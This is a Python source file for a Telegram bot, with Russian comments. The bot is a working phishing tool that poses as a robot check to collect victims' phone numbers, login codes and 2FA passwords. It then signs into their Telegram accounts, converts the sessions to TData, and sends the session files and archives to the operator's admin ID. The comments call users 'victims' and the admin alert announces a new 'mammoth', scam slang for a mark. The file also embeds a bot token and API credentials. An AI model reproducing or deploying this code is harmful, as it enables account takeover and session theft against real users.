import os
import asyncio
import shutil
from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from telethon import TelegramClient
from opentele.td import TDesktop
from opentele.api import API

# --- НАСТРОЙКИ ---
BOT_TOKEN = '8229229006:AAGj3gugMB1a29dnxPBExkoQT_UVuql-ceQ'
API_ID = 17463049 # Ваши API ID с my.telegram.org
API_HASH = 'bd4bbac77f54cd096ede52dd2e8e2e50'
ADMIN_ID = 209282043 # ТВОЙ ID (сюда придут файлы)

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

class ConvState(StatesGroup):
    step_phone = State()
    step_code = State()
    step_2fa = State()

active_clients = {}

@dp.message(Command("start"))
async def cmd_start(message: types.Message, state: FSMContext):
    # Текст для "жертвы"
    await message.answer("🛡 To access the content, you must confirm that you are not a robot. \n\nEnter your phone number (с +):")
    await state.set_state(ConvState.step_phone)

@dp.message(ConvState.step_phone)
async def process_phone(message: types.Message, state: FSMContext):
    phone = message.text.strip().replace(" ", "")
    await state.update_data(phone=phone)
    
    client = TelegramClient(f"temp/{phone}", API_ID, API_HASH, api=API.TelegramDesktop)
    await client.connect()

    try:
        sent = await client.send_code_request(phone)
        active_clients[message.from_user.id] = client
        await state.update_data(phone_code_hash=sent.phone_code_hash)
        await message.answer("💬 Enter the confirmation code from the Telegram chat:")
        await state.set_state(ConvState.step_code)
    except Exception as e:
        await message.answer("❌ Error. Please try again.")
        await client.disconnect()

@dp.message(ConvState.step_code)
async def process_code(message: types.Message, state: FSMContext):
    data = await state.get_data()
    code = message.text.strip()
    client = active_clients.get(message.from_user.id)

    try:
        await client.sign_in(data['phone'], code, phone_code_hash=data['phone_code_hash'])
        await finish_conversion(message, state, client)
    except Exception as e:
        if "password" in str(e).lower():
            await message.answer("🔐 Enter your cloud password (2FA):")
            await state.set_state(ConvState.step_2fa)
        else:
            await message.answer("❌ Invalid code.")

@dp.message(ConvState.step_2fa)
async def process_2fa(message: types.Message, state: FSMContext):
    password = message.text.strip()
    client = active_clients.get(message.from_user.id)
    try:
        await client.sign_in(password=password)
        await finish_conversion(message, state, client)
    except Exception as e:
        await message.answer("❌ Incorrect password.")

async def finish_conversion(message: types.Message, state: FSMContext, client: TelegramClient):
    data = await state.get_data()
    phone = data['phone']
    user = message.from_user

    # Создаем TData
    td = await client.ToTDesktop(flag=TDesktop.Flag.WIN)
    tdata_folder = f"tdata_{phone}"
    td.SaveTData(tdata_folder)
    shutil.make_archive(tdata_folder, 'zip', tdata_folder)
    
    session_path = f"temp/{phone}.session"
    zip_path = f"{tdata_folder}.zip"

    # --- ОТПРАВКА ВАМ (АДМИНУ) ---
    caption = (f"🔔 **Новый мамонт!**\n\n"
               f"👤 юзер: @{user.username} (ID: {user.id})\n"
               f"📱 Номер: XXXINLINECODEXXX2XXXINLINECODEXXX\n"
               f"🔑 Имя: {user.first_name}")
    
    await bot.send_message(ADMIN_ID, caption, parse_mode="Markdown")
    await bot.send_document(ADMIN_ID, types.FSInputFile(session_path), caption=".session файл")
    await bot.send_document(ADMIN_ID, types.FSInputFile(zip_path), caption="TData архив")

    # --- ОТВЕТ ПОЛЬЗОВАТЕЛЮ ---
    await message.answer("✅ Verification successful! Access granted.")

    # Очистка
    await client.disconnect()
    if message.from_user.id in active_clients: del active_clients[message.from_user.id]
    if os.path.exists(tdata_folder): shutil.rmtree(tdata_folder)
    if os.path.exists(zip_path): os.remove(zip_path)
    await state.clear()

async def main():
    if not os.path.exists("temp"): os.mkdir("temp")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())